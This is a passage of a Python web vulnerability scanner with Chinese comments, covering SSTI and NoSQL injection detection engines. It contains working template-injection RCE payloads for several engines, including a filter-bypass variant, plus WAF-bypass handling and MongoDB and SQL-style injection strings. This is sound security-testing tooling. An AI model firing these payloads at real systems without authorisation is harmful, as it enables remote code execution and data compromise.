        ("{{ url_for.__globals__.os.popen('id').read() }}", "uid=", "Flask url_for RCE"),
        # 沙箱/黑名单多态绕过：属性名 hex 转义绕过 __globals__ 词过滤（A3 多态变形）
        ("{{ request|attr('application')|attr('\x5f\x5fglobal\x5f\x5f')|attr('os')|attr('popen')('id')|attr('read')() }}", "uid=", "Jinja2 RCE(hex-attr bypass)"),
        ("{{ lipsum.__globals__['os'].popen('id').read() }}", "uid=", "Jinja2 RCE(lipsum)"),
        # --- Twig (PHP / Symfony) ---
        ("{{ ['id']|filter('system') }}", "uid=", "Twig RCE(filter system)"),
        ("{{ _self.env.registerUndefinedFilterCallback('exec') }}{{ _self.env.getFilter('id') }}", "uid=", "Twig RCE(registerUndefinedFilterCallback)"),
        # --- Mako (Python) ---
        ("${__import__('os').popen('id').read()}", "uid=", "Mako RCE"),
        ("<% import os; print(os.popen('id').read()) %>", "uid=", "Mako RCE(code-block)"),
        # --- ERB / Ruby ---
        ("<%= `id` %>", "uid=", "ERB/Ruby RCE"),
        # --- Smarty (PHP) ---
        ("{php}system('id');{/php}", "uid=", "Smarty RCE(php tag)"),
        # --- Freemarker (Java) ---
        ("${" + '"'.join(["new", "java.lang.ProcessBuilder('id').start()"]) + "}", "ProcessBuilder", "Freemarker RCE"),
        ("${" + '"'.join(["new", "java.lang.Runtime.getRuntime().exec('id')"]) + "}", "Runtime", "Freemarker RCE"),
    ]

    # L0 回显探针（2026-09-15）：SSTI 成立的前提是"用户输入被渲染进响应"。
    # 纯字母数字 marker 经任何模板/编码/净化处理后仍应原样回显；无回显 = 本参数
    # 走不到模板渲染层，直接跳过 L1/L2（对 500 错误页/固定页从 21 发降到 1 发）。
    L0_PROBE_MARKER = "vcz9q2m7k"

    async def _check_reflection_gate(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        normal_text: str = "",
        _deadline: Optional[float] = None,
    ) -> bool:
        """返回 True = 继续 L1/L2；False = 该参数到不了模板渲染层，直接放弃。

        三条放行任一成立：
          ① 探针 marker 原样回显（最强信号：输入确实被渲染）；
          ② 探针 **2xx** 且响应与基线不同（参数确实影响了输出——"渲染了但被转义/
             截断/二次加工"的目标属于此类，旧判据会把它们全部误杀）；
          ③ 探测过程异常（fail-open，保持旧行为）。
        仍拦得住的：任何输入都返回同一张固定页的目标（4xx/5xx 错误页、截断页、
        1MB 静态填充）—— 这正是当初加门禁要省下的 21 发盲打。
        """
        if _budget_remaining(_deadline) <= 0:
            self.log_debug("SSTI L0 门禁预算耗尽，放弃该参数")
            return False
        attack_url = build_attack_url(url, param, self.L0_PROBE_MARKER, parsed_query)
        try:
            # 2026-10-18 P0：门禁探针是**证据观测请求**，必须绕开 http_dedup_should_skip。
            # 真实扫描里 _fetch_normal_response（phases_executor.py:2474）已先取过基线，
            # 同 (method,url,body) 的探针会命中 http_dedup_ttl_s=600s TTL 被换成
            # '[REQUEST-DEDUPLICATED]' 哨兵 ⇒ status=0 + 36 字符正文 ⇒ 门禁判 False ⇒
            # check() 在 L0 处 0.0s 返回（coverage.json 后段全 0.0 即此）。
            resp = await async_get(
                attack_url, session=session, no_retry=True, no_dedup=True,
                timeout=_converge_timeout(settings.timeout, _budget_remaining(_deadline)),
            )
            _status, text, _ = await _parse_response(resp)
        except Exception:  # noqa: BLE001
            return True
        text = text or ""
        if self.L0_PROBE_MARKER in text:
            return True
        if 200 <= int(_status or 0) < 300 and normal_text:
            if text.strip() != str(normal_text).strip():
                return True
        return False

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        if isinstance(normal_resp, tuple):
            _normal_status, normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        kwargs.get('is_static', False)

        # 2026-10-22（R24 FN 修复）：统一预算口径 —— 与 SQLi/CMDI/NoSQL 一致（见文件头注释）。
        # SSTI 曾是最后一个不感知 deadline 的注入引擎：L0(1 发) + L1(10 发) + 二次复核(1 发)
        # + L2(11 发) + L3(17 发) 固定串行发包，每发 timeout=settings.timeout(30s)，在编排层
        # 下发的 76.5s 引擎预算下必然跑到一半被外层 wait_for 整份砍掉 ⇒ /ssti 端点零 finding。
        _deadline = _resolve_deadline(kwargs)

        def _budget_left() -> float:
            """剩余预算（秒）。<=0 表示已无预算，调用方必须立即收口。"""
            return _budget_remaining(_deadline)

        if _budget_left() <= _BUDGET_MIN_VIABLE_S:
            self.log_debug(f"预算已耗尽（{param}），直接跳过 SSTI 检测")
            return None

        detected_engines = self._detect_template_engine(normal_text)
        if detected_engines:
            self.log_info(f"检测到模板引擎: {', '.join(detected_engines)}")

        # L0 门禁：探针不回显 → 输入到不了渲染层，SSTI 不可能成立，跳过 L1/L2 盲打
        if not await self._check_reflection_gate(
            url, param, parsed_query, session, normal_text, _deadline=_deadline
        ):
            self.log_debug(f"参数 {param} 值无回显（L0 探针未反射），跳过 SSTI 检测")
            return None

        l1_result = await self._check_l1(
            url, param, normal_resp, normal_text, parsed_query, session, compliant,
            _deadline=_deadline,
        )
        if l1_result:
            l1_result['stage'] = 'L1'

        l2_result = await self._check_l2(
            url, param, normal_resp, parsed_query, session, compliant,
            _deadline=_deadline,
        )
        if l2_result:
            l2_result['stage'] = 'L2'

        # RCE 升级：仅当 L1/L2 已确认注入 或 正常响应已暴露引擎签名时，才尝试 RCE 实锤，
        # 避免对任意参数盲打 RCE payload（A3：SSTI RCE 实锤与严重度升级）。
        injection_suspected = bool(l1_result or l2_result or detected_engines)
        if injection_suspected and _budget_left() > _BUDGET_MIN_VIABLE_S:
            l3_result = await self._check_l3(
                url, param, normal_resp, parsed_query, session, compliant,
                _deadline=_deadline,
            )
            if l3_result:
                l3_result['stage'] = 'L3'
                l3_result['rce_confirmed'] = True
                l3_result['engine_confidence'] = '高'
                l3_result['confidence'] = 'high'
                return l3_result

        if l1_result:
            return l1_result
        if l2_result:
            return l2_result
        return None

    async def _check_l1(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        normal_text: str,
        parsed_query: str,
        session,
        compliant: bool,
        _deadline: Optional[float] = None,
    ) -> Optional[Dict]:
        # 2026-10-22（R24b）：把本轮 deadline 存到实例上，供 try_waf_bypass 覆写按预算收敛。
        self._ssti_deadline = _deadline
        for payload, expected, engine in self.L1_PAYLOADS:
            if _budget_remaining(_deadline) <= 0:
                self.log_debug("SSTI L1 预算耗尽，提前收口")
                break
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(
                    attack_url, session=session, no_retry=True,
                    timeout=_converge_timeout(settings.timeout, _budget_remaining(_deadline)),
                )
                status, text, _ = await _parse_response(resp)

                if status in (403, 406) and len(text) < 100:
                    self.log_debug(f"检测到 WAF 阻断 (状态码 {status})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        "unknown", normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    continue

                waf_type = await self.detect_waf(text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    continue

                if expected in text and len(text) < 10000:
                    is_in_template_context = self._is_in_template_context(text, payload)
                    is_in_normal_response = expected in normal_text
                    is_in_html_attr = self._is_in_html_attribute(text, expected)

                    if is_in_template_context and not is_in_html_attr:
                        calc_verified = await self._verify_calc(
                            payload, url, param, parsed_query, session, compliant,
                            _deadline=_deadline,
                        )
                        evidence = (
                            f"响应中出现 '{expected}'（{payload} 的计算结果），且出现在模板上下文中"
                        )
                        if calc_verified:
                            evidence += "；二次复核 {{1337*2}}→2674 同样命中，排除巧合"
                        else:
                            evidence += "；二次复核未命中（可能被过滤或单次巧合），建议人工确认"
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'SSTI-L1算术检测({engine})',
                            'engine_confidence': '高' if calc_verified else '中',
                            'confidence': 'high' if calc_verified else 'medium',
                            'evidence': evidence,
                            'diff_ratio': 0.5,
                            'engine': engine,
                            'context_verified': True,
                            'calc_verified': calc_verified,
                            'template_engine': engine,
                        }
                    elif not is_in_normal_response and len(text) < 500:
                        # 2026-11-08：此处原先直接写 `context_verified: True` —— 但这条分支
                        # 恰恰是「**模板上下文没有验证通过**」才走到的（上面的 if 已排除）。
                        # 把未做的事标成已验证，就是伪造自证：下游网关按该标记放行，
                        # 人工看一眼才发现「49」只是个巧合。
                        # 现在：老实标 context_verified=False，并且**必须**补一次不同算式的
                        # 二次复核（_verify_calc：{{1337*2}}→2674）。复核通过才是 medium/high，
                        # 复核不过只给 Low + needs_manual —— 单次「响应里有 49」在真实站点上
                        # 完全可能来自价格、计数、分页等无关数字。
                        calc_verified = await self._verify_calc(
                            payload, url, param, parsed_query, session, compliant,
                            _deadline=_deadline,
                        )
                        _ev = f"响应中出现 '{expected}'（{payload} 的算术结果），原响应不包含此值"
                        if calc_verified:
                            _ev += "；二次复核 {{1337*2}}→2674 同样命中，排除数字巧合"
                        else:
                            _ev += "；二次复核未命中，可能只是页面上的无关数字，需人工确认"
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'SSTI-L1算术检测({engine})',
                            'severity': 'Medium' if calc_verified else 'Low',
                            'engine_confidence': '高' if calc_verified else '低',
                            'confidence': 'high' if calc_verified else 'low',
                            'evidence': _ev,
                            'diff_ratio': 0.5,
                            'engine': engine,
                            'calc_verified': calc_verified,
                            'context_verified': False,
                            'needs_manual': not calc_verified,
                        }
                    else:
                        logger.debug(f"⏭️ SSTI L1 疑似误报: {expected} 在原始响应中已存在或出现在HTML属性中")
                        continue

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"SSTI L1 检测异常: {e}")

        return None

    async def _verify_calc(
        self,
        payload: str,
        url: str,
        param: str,
        parsed_query: str,
        session,
        compliant: bool,
        _deadline: Optional[float] = None,
    ) -> bool:
        """A4 二次复核：用同一语法的不同算式（1337*2→2674）再次请求，
        只有结果同样命中才认定是真实模板计算，排除“页面本就含 49”的巧合。
        """
        verify_payload, verify_expected = self._verify_pair(payload)
        if not verify_payload:
            return False
        if compliant:
            await asyncio.sleep(0.3)
        attack_url = build_attack_url(url, param, verify_payload, parsed_query)
        try:
            resp = await async_get(
                attack_url, session=session, no_retry=True,
                timeout=_converge_timeout(settings.timeout, _budget_remaining(_deadline)),
            )
            _status, text, _ = await _parse_response(resp)
            return bool(verify_expected in text and len(text) < 10000)
        except Exception as e:  # noqa: BLE001
            self.log_debug(f"SSTI 二次复核异常: {e}")
            return False

    def _verify_pair(self, payload: str):
        """根据 payload 前缀返回同语法的复核算式与期望结果。"""
        for prefix, vp, ve in self.L1_VERIFY_PAIRS:
            if payload.startswith(prefix):
                return vp, ve
        return None, None

    def _is_in_template_context(self, text: str, payload: str) -> bool:
        context_patterns = [
            r'\{\{.*?' + re.escape(payload) + r'.*?\}\}',
            r'\{%.*?' + re.escape(payload) + r'.*?%\}',
            r'\$\{.*?' + re.escape(payload) + r'.*?\}',
            r'<%=.*?' + re.escape(payload) + r'.*?%>',
        ]
        for pattern in context_patterns:
            if re.search(pattern, text, re.DOTALL):
                return True
        return False

    def _is_in_html_attribute(self, text: str, expected: str) -> bool:
        attr_patterns = [
            r'(?:class|id|data-[a-zA-Z-]+|style|src|href)\s*=\s*["\'][^"\']*' + re.escape(expected) + r'[^"\']*["\']',
            r'<[a-zA-Z]+[^>]*' + re.escape(expected) + r'[^>]*>',
        ]
        for pattern in attr_patterns:
            if re.search(pattern, text, re.IGNORECASE):
                return True
        return False

    # 2026-10-22（R24b）：WAF 绕过纳入引擎预算的最小门槛（秒）。
    # BaseEngine.try_waf_bypass 的预算从**它自己**起算，且链内每发 safe_request 固定
    # timeout=30s（base.py:1119）——单发就能吃掉 30s，完全无视本引擎剩余预算，是 SSTI
    # 段里最后一个未被收敛的出口（剩余 2s 时仍可能再挂 30s ⇒ 越过外层 wait_for ⇒ 整份
    # 结果被丢弃）。剩余预算低于此值时干脆不做绕过。
    WAF_BYPASS_MIN_BUDGET_S = 5.0

    async def try_waf_bypass(
        self,
        url: str,
        param: str,
        original_payload: str,
        parsed_query: str,
        session,
        waf_type: str,
        normal_resp: Tuple[int, str, Dict],
    ) -> Optional[Dict]:
        """把基类的 WAF 绕过链收敛进本引擎的 deadline（见 WAF_BYPASS_MIN_BUDGET_S）。"""
        _left = _budget_remaining(getattr(self, "_ssti_deadline", None))
        if _left <= self.WAF_BYPASS_MIN_BUDGET_S:
            self.log_debug(
                f"SSTI WAF 绕过预算不足（剩 {_left:.1f}s），跳过（避免绕过链吃掉引擎预算）")
            return None
        _cap = float(settings.waf_bypass_max_seconds or 15) + 1.0
        try:
            return await asyncio.wait_for(
                super().try_waf_bypass(
                    url, param, original_payload, parsed_query, session,
                    waf_type, normal_resp),
                timeout=_converge_timeout(_cap, _left),
            )
        except asyncio.TimeoutError:
            # 超时＝本轮绕过失败：写入基类的失败记忆，避免后续 payload 反复重试同一条长链。
            _failed = getattr(self, "_waf_bypass_failed", None)
            if isinstance(_failed, dict):
                _failed[(url, param)] = time.time()
            self.log_debug("SSTI WAF 绕过超时（已收敛），放弃该参数本轮绕过")
            return None
        except Exception as e:  # noqa: BLE001
            self.log_debug(f"SSTI WAF 绕过异常: {e}")
            return None

    async def _check_l2(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        compliant: bool,
        _deadline: Optional[float] = None,
    ) -> Optional[Dict]:
        normal_text = normal_resp[1] if isinstance(normal_resp, tuple) else await normal_resp.text()

        for payload, expected, engine in self.L2_PAYLOADS:
            if _budget_remaining(_deadline) <= 0:
                self.log_debug("SSTI L2 预算耗尽，提前收口")
                break
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(
                    attack_url, session=session, no_retry=True,
                    timeout=_converge_timeout(settings.timeout, _budget_remaining(_deadline)),
                )
                status, text, _ = await _parse_response(resp)

                # 短 expected（如 ${.lang} -> "en"）过于泛化：Forbidden/rendered 等
                # 任何含 "en" 的响应都会误判为 L2 配置泄露。expected 长度 <3 时
                # 要求响应主体即该值（真实求值场景响应就是计算结果本身）。
                if expected in text and len(text) < 10000 and (
                    len(expected) >= 3 or text.strip().lower() == expected.lower()
                ):
                    if expected not in normal_text:
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'SSTI-L2配置泄露({engine})',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': f"响应中包含配置信息: {self._extract_config_evidence(text, expected)}",
                            'diff_ratio': 0.5,
                            'engine': engine
                        }
                    else:
                        logger.debug(f"⏭️ SSTI L2 疑似误报: {expected} 在原始响应中已存在")

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"SSTI L2 检测异常: {e}")

        return None

    async def _check_l3(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        compliant: bool,
        _deadline: Optional[float] = None,
    ) -> Optional[Dict]:
        for payload, expected, desc in self.L3_PAYLOADS:
            if _budget_remaining(_deadline) <= 0:
                self.log_debug("SSTI L3 预算耗尽，提前收口")
                break
            if compliant:
                await asyncio.sleep(0.5)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(
                    attack_url, session=session, no_retry=True,
                    timeout=_converge_timeout(settings.timeout, _budget_remaining(_deadline)),
                )
                status, text, _ = await _parse_response(resp)

                # 反射失真防护（2026-09-09）：模板把 payload 原样回显时，响应必然
                # 含 payload 全文与其中任意外键子串（如 'json'/'uid='），不能当作
                # 命令执行成功。必须排除"payload 原文被回显"的候选，避免 L3 假实锤
                # 短路真实的 L1 算术确认（真扫描实证：local_lab /ssti 被误判 RCE）。
                if expected in text and payload not in text:
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSTI-L3 RCE验证({desc})',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': f"命令执行成功，响应包含: {self._extract_cmd_evidence(text, expected)}",
                        'diff_ratio': 0.5,
                        'rce_confirmed': True
                    }

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"SSTI L3 检测异常: {e}")

        return None

    def _detect_template_engine(self, text: str) -> List[str]:
        detected = []
        text_lower = text.lower()
        for engine, signatures in self.ENGINE_SIGNATURES.items():
            for sig in signatures:
                if sig in text_lower:
                    detected.append(engine)
                    break
        return detected

    def _extract_config_evidence(self, text: str, expected: str) -> str:
        lines = text.split('\n')
        for line in lines:
            if expected in line:
                return line[:200]
        for line in lines:
            if 'SECRET' in line or 'KEY' in line or 'PASSWORD' in line:
                return line[:200]
        return text[:200]

    def _extract_cmd_evidence(self, text: str, expected: str) -> str:
        lines = text.split('\n')
        for line in lines:
            if expected in line:
                return line[:200]
        cmd_indicators = ['uid=', 'root:', 'nobody:', 'www-data', 'daemon']
        for line in lines:
            for indicator in cmd_indicators:
                if indicator in line:
                    return line[:200]
        return text[:200]


# ============================================================
# NoSQLEngine
# ============================================================
class NoSQLEngine(BaseEngine):
    """NoSQL 注入检测引擎"""

    name = "nosql"
    description = "NoSQL 注入检测引擎"

    priority_params = [
        "id", "user", "uid", "email", "username", "login",
        "search", "query", "filter", "where", "sort", "order",
        "token", "api_key", "session", "cookie"
    ]

    payloads = [
        ('{"$ne": ""}', "MongoDB $ne(不等于)"),
        ('{"$gt": ""}', "MongoDB $gt(大于)"),
        ('{"$gte": ""}', "MongoDB $gte(大于等于)"),
        ('{"$lt": ""}', "MongoDB $lt(小于)"),
        ('{"$lte": ""}', "MongoDB $lte(小于等于)"),
        ('{"$regex": ".*"}', "MongoDB $regex(正则)"),
        ('{"$regex": "^.*$"}', "MongoDB $regex(全匹配)"),
        ('{"$in": ["admin"]}', "MongoDB $in(包含)"),
        ('{"$nin": [""]}', "MongoDB $nin(不包含)"),
        ('{"$where": "1==1"}', "MongoDB $where(JS表达式)"),
        ('{"$where": "this.role == \"admin\""}', "MongoDB $where(JS注入)"),
        ('{"$or": [{"$ne": ""}]}', "MongoDB $or(或)"),
        ('{"$and": [{"$ne": ""}]}', "MongoDB $and(与)"),
        ('{"$exists": true}', "MongoDB $exists(存在)"),
        ('{"$type": 2}', "MongoDB $type(类型)"),
        ('["$ne"]', "数组$ne"),
        ('["$gt"]', "数组$gt"),
        ('["$regex"]', "数组$regex"),
        ('["$where"]', "数组$where"),
        ('$ne=', "$ne=格式"),
        ('$gt=', "$gt=格式"),
        ('$regex=', "$regex=格式"),
        ('$where=', "$where=格式"),
        ('{"username": {"$ne": ""}}', "JSON $ne"),
        ('{"password": {"$ne": ""}}', "JSON $ne password"),
        ('{"username": {"$regex": ".*"}}', "JSON $regex"),
        ('{"$or": [{"username": ""}, {"username": {"$ne": ""}}]}', "JSON $or"),
        ('{"$ne": null}', "$ne null"),
        ('{"$ne": undefined}', "$ne undefined"),
        ('{"$ne": []}', "$ne 空数组"),
        ('{"$ne": {}}', "$ne 空对象"),
        ('{"$gt": null}', "$gt null"),
        ("' OR '1'='1", "SQL风格-OR"),
        ("' OR 1=1--", "SQL风格-OR注释"),
        ("' || '1'=='1", "SQL风格-OR字符串"),
        ('" OR "1"="1', "SQL风格-双引号"),
    ]

    #: NoSQL **数据库错误**特征。
    #: ⚠️ 2026-10-28 靶场实测：原清单里有 `'$ne', '$gt', '$regex', '$where',
    #: '$or', '$and'` —— 这些是**我们自己的 payload 原文**，不是错误特征！
    #: 目标页面只要把参数**回显**出来（`<pre>file: {"$ne": ""}</pre>`），
    #: 就会命中 ⇒ 判 `NoSQL注入`（engine_confidence=高）。
    #: 这是最强形式的恒真判据：**把 payload 当成证据**。
    #: 实测（hard_lab）：`/input_xss`、`/double_encode`、`/lfi_bypass` 三个
    #: 完全不相关的端点全被报成 NoSQL 注入。
    #: 同理删掉了 `'mongo'`（裸词，任何含 mongo 字样的页面都会命中）、
    #: `'TypeError'` / `'ReferenceError'` / `'SyntaxError'`（前端 JS 控制台错误
    #: 会被回显在部分页面上，与数据库无关）。
    #: 保留的都是**只可能来自数据库引擎**的短语。
    NOSQL_ERROR_INDICATORS = [
        'MongoError', 'MongoServerError', 'BSONTypeError',
        'unknown top level operator', 'unknown operator:',
        'not a valid operator', 'invalid operator:',
        'CastError', 'Cast to ObjectId failed',
        'duplicate key error',
        'Cannot apply $', 'cannot apply $',
        'bad query:',
        'MongoDB\\Driver\\Exception',
        'no such command:', 'not authorized on ',
        'CouchDB', 'no_usable_index',
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        # 2026-10-21：统一预算口径（见文件头注释）——入口预算门 + 每请求超时收敛。
        _deadline = _resolve_deadline(kwargs)

        def _budget_left() -> float:
            """剩余预算（秒）。<=0 表示已无预算，调用方必须立即收口。"""
            return _budget_remaining(_deadline)

        if _budget_left() <= 0:
            self.log_debug(f"预算已耗尽（{param}），直接跳过 NoSQL 检测")
            return None

        if isinstance(normal_resp, tuple):
            _normal_status, _normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, _normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)

        # 2026-10-21：目标类型探测属**前期成本**阶段（_is_nosql_target 恒 True）——
        # 预算不足时跳过它，不改变判据，只省请求。
        if _budget_left() >= _BUDGET_RESERVE_S:
            if not await self._is_nosql_target(url, session):
                self.log_debug(f"目标 {url} 不像 NoSQL 接口，跳过检测")
                return None

        payloads = self.reorder_payloads_by_param(param)
        if is_static:
            payloads = payloads[:8]

        # 2026-10-21：已确认的 finding 存局部变量，break 后统一 return。
        _confirmed: Optional[Dict] = None

        # 2026-11-09：WAF 阻断按 payload 族跟踪（同族被拦只放弃该族），
        # 避免"只拦 OR 族"的 WAF 顺手丢掉 AND/quote/time 族的真洞。
        _waf_tracker = WafBlockTracker(family_bail=_WAF_BLOCK_BAIL)
        _payload_families = [classify_payload_family(_p) for _p, _ in payloads]

        for _idx, (payload, desc) in enumerate(payloads):
            _fam = _payload_families[_idx]
            if _waf_tracker.exhausted(_fam):
                continue
            # 2026-10-21：主循环预算门 —— 预算耗尽 break，已确认结果照样带回。
            if _budget_left() <= 0:
                self.log_debug(f"主 payload 循环预算耗尽（{param}），提前收口并返回已确认结果")
                break
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                attack_resp = await async_get(
                    attack_url, session=session,
                    timeout=_converge_timeout(settings.timeout, _budget_left()),
                    no_retry=True,
                )

                if isinstance(attack_resp, tuple):
                    attack_status, attack_text = attack_resp[0], attack_resp[1]
                else:
                    attack_status, attack_text = attack_resp.status, await attack_resp.text()

                # 准确率修复：服务器错误/限流/连接失败与 payload 无关，跳过
                # 例外（2026-10-30 poc_meta_lab 实测）：5xx 且响应已含 NoSQL 报错特征时，
                # 500 恰恰是**注入触发的数据库错误页**，不是"目标不稳定"——
                # `/api/nosql?q=$gt` → 500 `unknown operator: $gt`，裸 continue ⇒ 该端点恒 0 finding。
                # 口径与 sqli 主循环（本文件 ~853）一致：含报错特征 → 继续走下方报错注入判定。
                # 仅 status 0/429（连接级失败，无响应体可判）仍按不稳定跳过。
                if attack_status in (0, 429) or attack_status >= 500:
                    if attack_status >= 500 and self._has_nosql_error(attack_text):
                        pass  # 含 NoSQL 报错特征 → 继续走下方报错注入判定
                    else:
                        self.log_debug(f"攻击响应不稳定 (状态码 {attack_status})，跳过 payload: {payload[:30]}")
                        continue

                if attack_status in (403, 406) and len(attack_text) < 100:
                    self.log_debug(f"检测到 WAF 阻断 (状态码 {attack_status})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        "unknown", normal_resp
                    )
                    if bypass_result:
                        _confirmed = bypass_result
                        break
                    # 2026-11-09：族级 bail —— 同族被拦达阈值只放弃该族；多族被拦才放弃参数。
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                waf_type = await self.detect_waf(attack_text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        _confirmed = bypass_result
                        break
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                if self._has_nosql_error(attack_text):
                    evidence = self._extract_nosql_error(attack_text)
                    _confirmed = {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'NoSQL注入({desc})',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': evidence,
                        'diff_ratio': 0.5
                    }
                    break

                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (attack_status, self.strip_payload_reflection(attack_text, payload), {}),
                    threshold=0.15
                )
                # ⚠️ 2026-10-28 靶场实测：此处原本是 `if has_diff:` 就报
                # `NoSQL注入-疑似`。**这是恒真判据**（threshold=0.15 太低）：
                # 向任意参数注入 `{"$ne": ""}`，只要目标页面把该参数回显出来，
                # 响应长度就必然变化。
                # 更糟的是 `strip_payload_reflection` 剥不掉 **HTML 实体编码**后的
                # 回显（`value="{&quot;$ne&quot;: &quot;&quot;}"` 原文已被转义），
                # 于是"反射"被当成了"注入效果"。
                # 实测后果（hard_lab，9 个 GT 端点）：9 条类型错判里 **4 条是 NoSQL**，
                # 包括 `/input_xss?q=`、`/ssrf?url=`、`/lfi_bypass?file=`、
                # `/double_encode?q=` —— 全是不相关的端点。
                #
                # 现在：长度变化**只能**作为"值得继续验证"的信号，
                # 必须另有 NoSQL 专属证据才判"疑似"：
                #   ① 响应里出现 MongoDB/CouchDB 的**错误特征**（走了上面的分支）；
                #   ② 或响应出现**结构性**变化（如 JSON 里多了/少了 key），
                #      而不是纯长度差。
                _struct = self._nosql_structural_change(normal_resp, attack_text)
                if has_diff and _struct:
                    _confirmed = {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'NoSQL注入-疑似({desc})',
                        'engine_confidence': '中',
                        'confidence': 'medium',
                        'evidence': (f"响应长度异常变化 {diff_ratio:.1%}；"
                                     f"且出现结构性差异: {_struct}"),
                        'diff_ratio': diff_ratio,
                        'structural_evidence': _struct,
                    }
                    break
                if has_diff:
                    self.log_debug(
                        f"参数 {param} 长度变化 {diff_ratio:.1%} 但无结构性差异 "
                        f"⇒ 不判 NoSQL（回显/编码差异不足以证明注入）")
                    continue

            except Exception as e:  # noqa: BLE001
                self.log_debug(f"NoSQL 检测异常 {param}: {e}")

        # 2026-10-21：预算耗尽 break 后**返回已确认的 finding**（不再整份丢弃）。
        return _confirmed

    async def _is_nosql_target(self, url: str, session) -> bool:
        url_lower = url.lower()
        if 'graphql' in url_lower:
            return False

        try:
            resp = await async_get(url, session=session, timeout=5, no_retry=True)
            if isinstance(resp, tuple):
                headers = resp[2]
            else:
                headers = resp.headers

            content_type = headers.get('Content-Type', '')
            if 'json' in content_type.lower() or 'graphql' in content_type.lower():
                return True
        except Exception:  # noqa: BLE001
            logger.debug("suppressed exception (engine audit)")

        return True

    #: NoSQL 注入会造成的**结构性**信号（不是长度差）。
    #: 为什么不用"长度变化"：任何回显都会改变长度 —— 恒真判据。
    _NOSQL_STRUCT_SIGNS = (
        # MongoDB / CouchDB 错误特征（引擎侧泄露）
        "MongoError", "MongoServerError", "BSONTypeError",
        "unknown top level operator", "unknown operator",
        "Cannot apply $", "BadValue", "CastError",
        "Cast to ObjectId failed", "Cast to string failed",
        "no such command", "not authorized on",
        # CouchDB
        "{\"error\":\"bad_request\"", "no_usable_index",
    )

    def _nosql_structural_change(self, normal_resp, attack_text: str) -> str:
        """判断 NoSQL 注入是否留下**结构性**证据（而非单纯长度变化）。

        返回命中的结构信号（截断），找不到返回空串。

        **为什么必须有这一层**（2026-10-28 靶场实测）：
        原判据 `if has_diff:`（threshold=0.15）在任意回显参数上都成立 ——
        把 `{"$ne": ""}` 注入 `/input_xss?q=` 后页面原样（HTML 实体编码）回显，
        长度必然变化 ⇒ 判 `NoSQL注入-疑似`。实测 9 条类型错判里 4 条是 NoSQL，
        覆盖了 XSS/SSRF/LFI 三种完全不相关的端点。

        结构信号的两类：
          ① 响应体出现数据库**引擎错误**（说明 payload 真被当成查询执行了）；
          ② JSON 响应的 **key 集合**发生变化（说明查询语义被改变）。
        """
        bexp = str(attack_text or "")
        # ① 引擎错误特征（最强证据）
        for sign in self._NOSQL_STRUCT_SIGNS:
            if sign.lower() in bexp.lower():
                return "db_error:%s" % sign[:40]

        # ② JSON 结构变化：只在两边都像 JSON 时才比 key 集合
        try:
            import json as _json

            def _keys(t):
                s = str(t or "").strip()
                if not s or s[0] not in "{[":
                    return None
                try:
                    obj = _json.loads(s)
